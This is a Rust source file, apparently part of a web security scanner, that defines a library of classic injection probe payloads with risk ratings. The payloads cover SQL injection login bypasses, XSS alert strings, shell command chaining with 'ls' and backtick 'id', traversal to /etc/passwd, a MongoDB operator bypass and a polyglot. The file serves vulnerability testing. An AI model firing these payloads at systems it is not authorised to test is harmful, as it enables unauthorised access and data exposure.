use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
pub enum PayloadCategory {
    SQLInjection,
    CrossSiteScripting,
    CommandInjection,
    LocalFileInclusion,
    RemoteCodeExecution,
    NoSQLInjection,
    ExperimentalPolyglot,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PayloadTemplate {
    pub id: String,
    pub category: PayloadCategory,
    pub raw: String,
    pub description: String,
    pub risk_level: u8, // 1-10
}

pub struct TemplateLibrary;

impl TemplateLibrary {
    pub fn get_all() -> Vec<PayloadTemplate> {
        vec![
            // SQL Injection
            PayloadTemplate {
                id: "sqli-1".into(),
                category: PayloadCategory::SQLInjection,
                raw: "' OR '1'='1".into(),
                description: "Basic tautology for bypass".into(),
                risk_level: 3,
            },
            PayloadTemplate {
                id: "sqli-2".into(),
                category: PayloadCategory::SQLInjection,
                raw: "admin'--".into(),
                description: "Classic admin login bypass".into(),
                risk_level: 4,
            },
            PayloadTemplate {
                id: "sqli-3".into(),
                category: PayloadCategory::SQLInjection,
                raw: "') UNION SELECT NULL,NULL,NULL--".into(),
                description: "Union based enumeration probe".into(),
                risk_level: 7,
            },
            // XSS
            PayloadTemplate {
                id: "xss-1".into(),
                category: PayloadCategory::CrossSiteScripting,
                raw: "<script>alert(1)</script>".into(),
                description: "Basic script alert".into(),
                risk_level: 5,
            },
            PayloadTemplate {
                id: "xss-2".into(),
                category: PayloadCategory::CrossSiteScripting,
                raw: "<img src=x onerror=alert(1)>".into(),
                description: "Onerror event handler injection".into(),
                risk_level: 6,
            },
            PayloadTemplate {
                id: "xss-3".into(),
                category: PayloadCategory::CrossSiteScripting,
                raw: "javascript:alert(1)".into(),
                description: "URI handler injection".into(),
                risk_level: 4,
            },
            // Command Injection
            PayloadTemplate {
                id: "cmd-1".into(),
                category: PayloadCategory::CommandInjection,
                raw: "; ls -la".into(),
                description: "Basic shell command chaining".into(),
                risk_level: 8,
            },
            PayloadTemplate {
                id: "cmd-2".into(),
                category: PayloadCategory::CommandInjection,
                raw: "`id`".into(),
                description: "Backtick command execution".into(),
                risk_level: 9,
            },
            // LFI
            PayloadTemplate {
                id: "lfi-1".into(),
                category: PayloadCategory::LocalFileInclusion,
                raw: "../../../etc/passwd".into(),
                description: "Unix password file traversal".into(),
                risk_level: 8,
            },
            // NoSQL
            PayloadTemplate {
                id: "nosql-1".into(),
                category: PayloadCategory::NoSQLInjection,
                raw: "{\"$gt\": \"\"}".into(),
                description: "MongoDB greater-than bypass".into(),
                risk_level: 6,
            },
            // Polyglot
            PayloadTemplate {
                id: "poly-1".into(),
                category: PayloadCategory::ExperimentalPolyglot,
                raw: "jaVasCript:/*-/*`/*\\'/*\"/*-*/alert(1)//" .into(),
                description: "Multi-context escape sequence".into(),
                risk_level: 10,
            },
        ]
    }
}
